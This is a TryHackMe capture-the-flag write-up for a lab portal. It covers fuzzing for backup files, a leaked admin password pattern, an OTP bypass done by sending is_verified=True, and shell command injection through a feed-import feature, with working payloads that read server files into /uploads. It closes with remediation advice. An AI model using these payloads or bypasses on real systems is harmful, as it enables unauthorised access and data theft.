# TryHackMe — Interceptor Banner (MediaHub) Write-up

**Difficulty:** Easy / Medium  
**Category:** Web Exploitation, API Tampering, Source Leak, Command Injection  
**Target:** MediaHub Internal Portal  
**Flag:** `THM{REDACTED}`

---

## Overview

MediaHub is an internal content portal used by journalists and editors to manage publishing. The application is protected by a primary login flow and a secondary Two-Factor Authentication (OTP) verification system.

The objective is to bypass the authentication and verification controls by observing and manipulating the HTTP traffic between the frontend and backend APIs, escalate to an administrative session, and achieve system command execution through the post-authentication **Import Feed** feature.

---

## 1. Reconnaissance & Enumeration

Initial directory and file enumeration was performed against the target web server (`Apache/2.4.41 (Ubuntu)`).

### Handling the Catch-All Fallback Page

During initial enumeration, almost every non-existent path returned `HTTP 200 OK` with a consistent size of **`1491` bytes** (the application fallback page). Filtering this response length was critical to avoid false positives.

```bash
# Example ffuf scan filtering the 1491-byte fallback
ffuf -u http://<TARGET_IP>/FUZZ \
  -w /usr/share/seclists/Discovery/Web-Content/common.txt \
  -e .php \
  -fs 1491 \
  -mc 200,301,302,403 \
  -c -t 40
```

### Gobuster Results

```bash
gobuster dir -u http://<TARGET_IP>/ \
  -w /usr/share/wordlists/seclists/Discovery/Web-Content/common.txt \
  -x txt,php,bak,zip,pdf \
  --exclude-length 1491
```

Key findings:
- `/assets` (`301`) — contained custom JavaScript (`/assets/core.js`, 12,646 bytes)
- `/javascript` (`301`)
- `/uploads` (`301`) — **directory listing enabled**
- `/phpmyadmin` (`301`)
- `/config.php` (`200`, 0 bytes)
- `/dashboard.php` (`302` → `login.php`)
- `/logout.php` (`302` → `index.php`)
- `/search.php` (`302` → `login.php`)
- `/header.php` (`200`, 1231 bytes) & `/footer.php` (`200`, 85 bytes)
- `/login.php` (`200`, 2874 bytes)

### Writable Upload Directory Discovery

Requesting `/uploads/` revealed directory indexing enabled:

```text
Index of /uploads
avatar_1_79703589010e3b8f.png (259K)
```

- The filename convention `avatar_1_<hash>.png` indicated that **`user_id=1`** belongs to the admin user.
- More importantly, `/uploads/` being web-accessible and writable by the web server (`www-data`) would later serve as a file exfiltration sink during command injection.

---

## 2. Source Code Leak: `login.php.bak`

### Why `.php.bak` Was Missed Initially

Standard extension fuzzing with `-x php,bak` only appends extensions to the base word:

- Word: `login`
- Extensions tested: `login`, `login.php`, `login.bak`, `login.txt`
- **Missed:** `login.php.bak` (double extension)

Gobuster and Feroxbuster do not automatically chain extensions. In addition, Feroxbuster's auto-filter can mistakenly suppress real pages or backups if their response size is close to a 404-like page.

### Catching Double-Extension Backups

To reliably detect `.php.bak` files, either include `php.bak` in the extension list or run a targeted backup check on known PHP files:

```bash
# Method 1: Explicit double-extension in ffuf
ffuf -u http://<TARGET_IP>/FUZZ \
  -w /usr/share/seclists/Discovery/Web-Content/common.txt \
  -e .php,.php.bak,.php~,.bak,.old,.save,.swp \
  -fs 1491 -mc 200 -c -t 40
```


This successfully uncovered `login.php.bak` (note the `.bak` files returning `1491c` in raw output are false positives from the fallback page).

### `login.php.bak` Contents

```php
<?php
include "header.php";

/*
|--------------------------------------------------------------------------
| Developer Note (temporary)
|--------------------------------------------------------------------------
| Admin test account for staging environment
| Email: admin@mediahub.thm
|
| Password policy reminder:
| Admin password follows company format:
| MediaHub + any year
|
| TODO: remove before production deployment
*/
?>
```

### Credentials Identified

- **Email:** `admin@mediahub.thm`
- **Password Policy:** `MediaHub` + any year → guessed **`MediaHub2026`**

---

## 3. Stage 1: Admin Login (`api_login.php`)

Inspecting `login.php` showed that the login form sends `FormData` via `fetch("api_login.php")` and expects JSON containing `{ok, message, redirect, error}`.

Authenticating with the leaked admin credentials:

```http
POST /api_login.php HTTP/1.1
Host: 10.114.172.245
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:140.0) Gecko/20100101 Firefox/140.0
Accept: */*
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate, br
Referer: http://10.114.172.245/login.php
Content-Type: multipart/form-data; boundary=----geckoformboundary6d869a85d4fa9fc37aacf49427d246
Content-Length: 300
Origin: http://10.114.172.245
Connection: keep-alive
Cookie: PHPSESSID=994pvo0bvnr161mebgqm7gua6q
Priority: u=0

------geckoformboundary6d869a85d4fa9fc37aacf49427d246
Content-Disposition: form-data; name="email"

admin@mediahub.thm
------geckoformboundary6d869a85d4fa9fc37aacf49427d246
Content-Disposition: form-data; name="password"

MediaHub2026
------geckoformboundary6d869a85d4fa9fc37aacf49427d246--
```

**Response:**

```json
{"ok":true,"message":"Login success. OTP required.","redirect":"otp.php"}
```

Directly requesting `/dashboard.php` with this session cookie resulted in a redirect back to the OTP/login flow, confirming the second factor is enforced server-side.

---

## 4. Stage 2: OTP Bypass via Parameter Tampering (Mass Assignment)

### Analyzing `otp.php`

The OTP page contains no hidden fields and hardcodes the redirect to `dashboard.php` on success:

```javascript
const payload = new FormData(form);

const res = await fetch("verify_otp.php", {
  method: "POST",
  body: payload
});

const data = await res.json();

if (!data.ok) {
  msg.innerHTML = `<div class="alert alert-danger py-2 mb-0">${data.error}</div>`;
  btn.disabled = false;
  return;
}

msg.innerHTML = `<div class="alert alert-success py-2 mb-0">${data.message}</div>`;
setTimeout(() => {
  window.location = "dashboard.php";
}, 700);
```

### Baseline Verification Attempt

Intercepting `POST /verify_otp.php` with a dummy OTP (`123456`):

```http
POST /verify_otp.php HTTP/1.1
Host: 10.114.172.245
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:140.0) Gecko/20100101 Firefox/140.0
Accept: */*
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate, br
Referer: http://10.114.172.245/otp.php
Content-Type: multipart/form-data; boundary=----geckoformboundaryf7a3fbc09320789eee51b36c6b77b9fa
Content-Length: 170
Origin: http://10.114.172.245
Connection: keep-alive
Cookie: PHPSESSID=tmv8tdam9pa6k68285eb6d8fgg
Priority: u=0

------geckoformboundaryf7a3fbc09320789eee51b36c6b77b9fa
Content-Disposition: form-data; name="otp"

123456
------geckoformboundaryf7a3fbc09320789eee51b36c6b77b9fa--
```

**Response:**

```json
{"ok":false,"error":"Invalid OTP. Try again.","is_verified":false}
```

Notice the backend response exposes an `is_verified` boolean field.

### Tampering the Request

Replacing the `otp` parameter with the `is_verified` parameter set to `True`:

```http
POST /verify_otp.php HTTP/1.1
Host: 10.114.172.245
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:140.0) Gecko/20100101 Firefox/140.0
Accept: */*
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate, br
Referer: http://10.114.172.245/otp.php
Content-Type: multipart/form-data; boundary=----geckoformboundaryf7a3fbc09320789eee51b36c6b77b9fa
Content-Length: 176
Origin: http://10.114.172.245
Connection: keep-alive
Cookie: PHPSESSID=tmv8tdam9pa6k68285eb6d8fgg
Priority: u=0

------geckoformboundaryf7a3fbc09320789eee51b36c6b77b9fa
Content-Disposition: form-data; name="is_verified"

True
------geckoformboundaryf7a3fbc09320789eee51b36c6b77b9fa--
```

**Response:**

```json
{"ok":true,"message":"OTP verified. Redirecting..."}
```

**Root Cause:** The `verify_otp.php` endpoint performs an unsafe mass assignment or directly trusts the client-supplied `is_verified` parameter to update the session/verification state instead of strictly validating the server-side OTP.

Following the redirect to `dashboard.php` now grants full access to the authenticated admin dashboard.

---

## 5. Stage 3: Command Injection via "Import Feed"

Within the authenticated dashboard is an **Import Feed** feature:

> *"Paste a valid RSS/Atom feed URL. The server fetches it and returns the raw output. If the server has no internet, you'll see: Internet not connected."*

The backend executes a shell command such as `curl -m 4 <user_input>` without quoting or sanitizing the URL input.

### Why `; cat` and `ls -la` Break the Application

Attempting direct command chaining with `;`:

```text
http://example.com ; cat /var/www/user.txt > /var/www/html/uploads/out.txt
```

Resulted in:

```text
curl: (28) Connection timed out after 4000 milliseconds
curl: (6) Could not resolve host: cat
curl: (3) URL using bad/illegal format or missing URL
```

Why?
1. The `;` separator was stripped/blocked or treated as part of the outer command invocation, causing `curl` to receive `cat` and `/var/www/...` as additional URL arguments.
2. Because the command substitution/arguments are unquoted, output containing spaces or newlines undergoes word splitting.
3. Sending `http://example.com ; http://127.0.0.1/$(ls -la)` caused massive instability / DoS on the web app: `ls -la` output was split by whitespace, injecting permissions strings like `-rw-r--r--` and `drwxr-xr-x` as command-line flags to `curl`, while filenames were treated as separate hostnames. This caused `curl` to hang/spawn erratic connections and exhaust PHP/Apache workers.

### Confirming Command Execution Context

Using command substitution inside the URL path (`$(...)`) worked without needing `;`. When `id` output was word-split into hostnames, `curl` leaked the values in DNS resolution errors:

```text
curl: (6) Could not resolve host: gid=33(www-data)
curl: (6) Could not resolve host: groups=33(www-data),1002(findgroup),1003(websql)
```

This confirmed:
- **Command injection** is present via `$()`.
- Execution context is **`www-data`** (`uid=33(www-data)`).

### Exfiltrating Output to `/uploads/`

Because multi-word stdout breaks the outer `curl` invocation, all commands must redirect their stdout to a file inside the writable `/uploads/` directory (or `/proc/self/cwd/uploads/`), returning nothing to the outer shell.

Using shell redirection without spaces (`<` and `>`):

```text
http://example.com ; http://127.0.0.1/$(cat</var/www/user.txt>/var/www/html/uploads/src.txt)
```

Equivalent variations (using `${IFS}` if spaces are required):

```text
http://127.0.0.1/$(ls${IFS}-la${IFS}/var/www/html>/var/www/html/uploads/ls.txt)
http://127.0.0.1/$(find${IFS}/${IFS}-name${IFS}"*flag*">/var/www/html/uploads/find.txt)
```

### Retrieving the Flag

Requesting the written file over HTTP:

```bash
curl -s http://<TARGET_IP>/uploads/src.txt
```

**Output:**

```text
THM{REDACTED}
```

---

## 6. Attack Chain Summary

1. **Directory Fuzzing (with wildcard filtering):** Filtered the 1491-byte fallback page and discovered `/uploads/` (index listing + `avatar_1_...png` hinting at `user_id=1`), `/assets/core.js`, and core PHP files.
2. **Backup File Discovery:** Caught `login.php.bak` by testing double extensions (`.php.bak`), leaking `admin@mediahub.thm` and password policy `MediaHub + year`.
3. **Authentication:** Logged in via `POST /api_login.php` using `admin@mediahub.thm : MediaHub2026`, triggering the `otp.php` stage.
4. **OTP Bypass (Mass Assignment):** Intercepted `POST /verify_otp.php` and replaced `otp=123456` with `is_verified=True`, forcing the session into a verified state.
5. **OS Command Injection:** Exploited the unquoted server-side `curl` in the **Import Feed** feature using `$()` command substitution.
6. **Exfiltration:** Avoided word-splitting/DoS by redirecting output directly to `/var/www/html/uploads/src.txt` inside the substitution and reading the flag over HTTP.

---

## 7. Remediation & Takeaways

- **Never leave backup/source files in webroot:** Remove `.bak`, `.old`, `~`, `.swp`, and archive files from production; block them at the web server level.
- **Test double extensions in fuzzing:** Tools like `gobuster`/`feroxbuster` need `php.bak` explicitly passed to `-x` or a dedicated backup pattern wordlist.
- **Server-side state validation:** Never trust client-supplied fields like `is_verified=True` in an OTP verification endpoint; enforce strict server-side session state and verify the actual OTP code.
- **Avoid shelling out for HTTP requests:** Use PHP cURL/Guzzle libraries instead of `shell_exec("curl ...")`. If unavoidable, use `escapeshellarg()` and restrict allowed protocols.
- **Disable execution and listing in `/uploads`:** Prevent directory indexing, restrict write permissions, and ensure uploaded content cannot be used as an arbitrary file drop for shell output.
